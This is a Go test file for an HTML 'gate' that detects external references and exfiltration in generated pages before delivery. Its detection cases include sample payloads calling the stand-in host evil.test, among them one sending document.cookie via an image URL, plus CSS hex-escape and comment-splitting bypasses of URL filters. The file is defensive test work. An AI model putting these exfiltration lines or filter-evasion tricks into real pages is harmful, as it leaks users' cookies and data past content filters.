package gate

import "testing"

func TestW3CWhitelisted(t *testing.T) {
	// SVG xmlns/xlink standards URIs must NOT trip the gate (d2 SVG carries them).
	svg := `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">`
	if leaks := Scan(svg); len(leaks) != 0 {
		t.Errorf("w3.org URIs should be whitelisted, got leaks: %v", leaks)
	}
}

func TestExternalRefsCaught(t *testing.T) {
	// DEP flags src=/href= attributes with a quoted absolute or root value,
	// and CSS url(https://…) references (a remote font/image phones home too).
	cases := []string{
		`<script src="https://cdn.example.com/x.js"></script>`,
		`<link href="/fonts/remote.css">`,
		`<img src='https://evil.test/x.png'>`,
		`<style>@font-face{src:url(https://fonts.gstatic.com/x.woff2)}</style>`,
		`<div style="background:url('http://cdn.test/bg.png')"></div>`,
	}
	for _, c := range cases {
		if leaks := Scan(c); len(leaks) == 0 {
			t.Errorf("expected a leak in %q", c)
		}
	}
}

func TestAuthoredTextNotFlagged(t *testing.T) {
	// Prose / code mentioning a URL or the gate's own pattern is NOT a leak —
	// only a real src=/href= attribute with an absolute/root value is (DEP).
	clean := []string{
		`<p>fetch from http://example.com to see it</p>`,
		`<code>src=//host</code> documents the gate`,
		`<a href='quickstart.html'>relative link</a>`,
		`<script src='search-index.js' defer></script>`,
		`<svg xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="#node"></a></svg>`,
		`<rect fill="url(#gradient)"/>`,
		`<div style="background:url(local.png)"></div>`,
	}
	for _, c := range clean {
		if leaks := Scan(c); len(leaks) != 0 {
			t.Errorf("authored/relative content should be clean: %q -> %v", c, leaks)
		}
	}
}

func TestCleanPagePasses(t *testing.T) {
	page := `<!doctype html><html><head><style>:root{--x:1}</style>` +
		`<script src='search-index.js' defer></script></head>` +
		`<body><svg xmlns="http://www.w3.org/2000/svg"></svg></body></html>`
	if err := Enforce(map[string]string{"index.html": page}); err != nil {
		t.Errorf("clean page should pass: %v", err)
	}
}

// REGRESSION (Finding A — too broad): authored prose that documents the gate's
// own url()/href patterns must NOT be flagged. The url() branch now requires the
// scheme's `//`, so `url(https:)` (no host) in prose stays clean. Guards against
// re-broadening that re-refused self-doc's security-gate page.
func TestProseUrlNotFlagged(t *testing.T) {
	clean := []string{
		`<div>the gate forbids url(https:) and src=// CDN-ish refs.</div>`,
		`<p>…CDN-ish src=// / href=// / url(https:).</p>`,
		`<code>url(https:)</code> is documented, not fetched`,
	}
	for _, c := range clean {
		if leaks := Scan(c); len(leaks) != 0 {
			t.Errorf("prose documenting the pattern should be clean: %q -> %v", c, leaks)
		}
	}
}

// REGRESSION (Finding B — too narrow): an inline <script> that exfils via a
// real http(s) URL must be caught even though it is not a src=/href= attribute.
func TestInlineScriptExfilCaught(t *testing.T) {
	cases := []string{
		`<script>fetch('https://evil.test/x')</script>`,
		`<script>new Image().src="https://evil.test/p.gif?"+document.cookie</script>`,
		`<script>location='https://evil.test/'</script>`,
		"<script>import(`https://evil.test/m.js`)</script>",
	}
	for _, c := range cases {
		if leaks := Scan(c); len(leaks) == 0 {
			t.Errorf("inline-script exfil must be caught: %q", c)
		}
	}
}

// The W3C SVG namespace used from JS (createElementNS) and a license-banner URL
// surrounded by whitespace (the inlined svg-pan-zoom kit carries one) must stay
// CLEAN — the exfil pass only flags value-shaped URLs, and w3.org is whitelisted.
func TestInlineScriptBenignNotFlagged(t *testing.T) {
	clean := []string{
		`<script>document.createElementNS('http://www.w3.org/2000/svg','svg')</script>`,
		`<script>/*! svg-pan-zoom plugin https://github.com/foo/bar v1 */ var x=1;</script>`,
	}
	for _, c := range clean {
		if leaks := Scan(c); len(leaks) != 0 {
			t.Errorf("benign in-script content should be clean: %q -> %v", c, leaks)
		}
	}
}

// NEW 2 (2026-08-12): a reader-clickable <a href="https://…"> fetches nothing on
// load, so it must NOT block freeze — a document may cite the web and still be
// delivered. Loader href (<link>/<base>) and any src= stay blocked.
func TestReaderLinkAllowed_LoaderHrefBlocked(t *testing.T) {
	clean := []string{
		`<a href="https://gitea.example/issues/51">ticket 51</a>`,
		`<a href='http://example.com/x'>plain http anchor</a>`,
		`<p>See <a href="https://docs.example/spec#section">the spec</a>.</p>`,
		`<area href="https://example.com/map">`,
	}
	for _, c := range clean {
		if leaks := Scan(c); len(leaks) != 0 {
			t.Errorf("a reader-clickable anchor must be clean: %q -> %v", c, leaks)
		}
	}
	leaky := []string{
		`<link rel="stylesheet" href="https://cdn.example/x.css">`,
		`<link href="/fonts/remote.css">`,
		`<base href="https://cdn.example/">`,
		`<link rel="icon" href="https://cdn.example/favicon.ico">`,
	}
	for _, c := range leaky {
		if leaks := Scan(c); len(leaks) == 0 {
			t.Errorf("a loader href must still leak: %q", c)
		}
	}
}

func TestMermaidRefused(t *testing.T) {
	page := `<body><div class="mermaid">graph TD; A-->B</div></body>`
	if !HasMermaid(page) {
		t.Fatal("should detect live mermaid div")
	}
	if err := Enforce(map[string]string{"p.html": page}); err == nil {
		t.Error("un-baked mermaid must be refused loudly")
	}
}

func TestB16_SixExternalRefBypassVectorsCaught(t *testing.T) {
	leaky := []struct {
		name string
		html string
	}{
		{"css_url_protocol_relative_style_tag", `<style>body{background:url(//evil.test/bg.png)}</style>`},
		{"css_url_protocol_relative_inline_style", `<div style="background:url('//evil.test/bg.png')"></div>`},
		{"css_import_https", `<style>@import "https://evil.test/a.css";</style>`},
		{"css_import_http", `<style>@import 'http://evil.test/a.css';</style>`},
		{"css_import_protocol_relative", `<style>@import url(//evil.test/a.css);</style>`},
		{"svg_use_href_https", `<svg><use href="https://evil.test/defs.svg#i"/></svg>`},
		{"svg_use_xlink_href_protocol_relative", `<svg><use xlink:href="//evil.test/defs.svg#i"/></svg>`},
		{"object_data_https", `<object data="https://evil.test/app.swf"></object>`},
		{"embed_src_protocol_relative", `<embed src="//evil.test/app.swf">`},
		{"meta_refresh_https", `<meta http-equiv="refresh" content="0;url=https://evil.test/">`},
		{"meta_refresh_protocol_relative", `<meta http-equiv=refresh content="5; URL=//evil.test/">`},
		{"unquoted_src_https", `<img src=https://evil.test/p.png>`},
		{"unquoted_src_protocol_relative", `<script src=//evil.test/x.js></script>`},
		{"unquoted_link_href_https", `<link rel=stylesheet href=https://evil.test/s.css>`},
	}
	for _, tc := range leaky {
		if leaks := Scan(tc.html); len(leaks) == 0 {
			t.Errorf("%s: expected leak detection for %q", tc.name, tc.html)
		}
	}

	// Positive controls: local <use>, local @import, clickable <a href=...>, and prose stay clean.
	clean := []string{
		`<svg><use href="#local-icon"/></svg>`,
		`<svg><use xlink:href="#local-icon"/></svg>`,
		`<style>@import "local.css";</style>`,
		`<a href=https://example.com/unquoted>ok</a>`,
		`<meta http-equiv="refresh" content="0;url=next.html">`,
	}
	for _, c := range clean {
		if leaks := Scan(c); len(leaks) != 0 {
			t.Errorf("clean markup falsely flagged: %q -> %v", c, leaks)
		}
	}
}

func TestBlocker1_CSSHexEscapeAndCommentBypassCaught(t *testing.T) {
	leaky := []struct {
		name string
		html string
	}{
		{
			name: "inline_style_hex_escape_url",
			html: `<svg style="background-image: \75 rl(http://127.0.0.1:9999/exfil)"></svg>`,
		},
		{
			name: "style_tag_comment_split_url",
			html: `<style>.x{background:u/*hi*/rl(https://cdn.example/a.png)}</style>`,
		},
		{
			name: "style_tag_hex_escape_import",
			html: `<style>\40 import "https://cdn.example/x.css";</style>`,
		},
		{
			name: "style_tag_comment_split_import",
			html: `<style>@import/*c*/"https://cdn.example/x.css";</style>`,
		},
		{
			name: "inline_style_escaped_scheme",
			html: `<div style="background:url(\68 ttp://evil.test/p.png)"></div>`,
		},
		{
			name: "style_tag_unclosed_comment_then_url_outside_or_multi_hex",
			html: `<style>.x{background:\75\72\6c (//evil.test/x.png)} /* trailing</style>`,
		},
	}
	for _, tc := range leaky {
		if leaks := Scan(tc.html); len(leaks) == 0 {
			t.Errorf("%s: expected leak detection for %q", tc.name, tc.html)
		}
	}

	// Positive controls: local CSS with comments/local urls/svg gradient remains clean.
	clean := []string{
		`<style>/* local styles */ .x{background:url(local.png)} @import "local.css";</style>`,
		`<div style="color:var(--accent);background:url(local.png)"></div>`,
		`<svg style="fill:url(#grad)"></svg>`,
	}
	for _, c := range clean {
		if leaks := Scan(c); len(leaks) != 0 {
			t.Errorf("clean CSS falsely flagged: %q -> %v", c, leaks)
		}
	}
}
